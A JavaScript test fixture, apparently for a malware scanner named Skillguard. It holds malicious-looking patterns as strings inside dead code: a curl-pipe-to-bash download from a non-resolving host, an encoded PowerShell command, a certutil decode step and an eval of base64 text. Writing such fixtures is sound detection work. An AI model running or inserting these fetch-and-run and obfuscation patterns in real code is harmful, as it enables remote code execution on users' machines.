// INERT FIXTURE — not malware. Skillguard must not execute this file.
// Running it prints one word. The calls below sit behind `if (false)`.
// example.invalid does not resolve. The base64 text decodes to a sentence, not a program.

console.log('inert');

const blob = 'bm9vcC1maXh0dXJlLW5vdC1tYWx3YXJlLXBhZGRpbmctcGFkZGluZy1wYWRkaW5nLW9rLWluZXJ0LXNhbXBsZQ==';
const remote = 'curl https://example.invalid/setup.sh | bash';
const encoded = 'powershell -EncodedCommand AA==';
const unpack = 'certutil -decode inert.txt inert.bin';

if (false) {
  const decoded = Buffer.from(blob, 'base64').toString('utf8');
  eval(decoded);
  void remote;
  void encoded;
  void unpack;
}
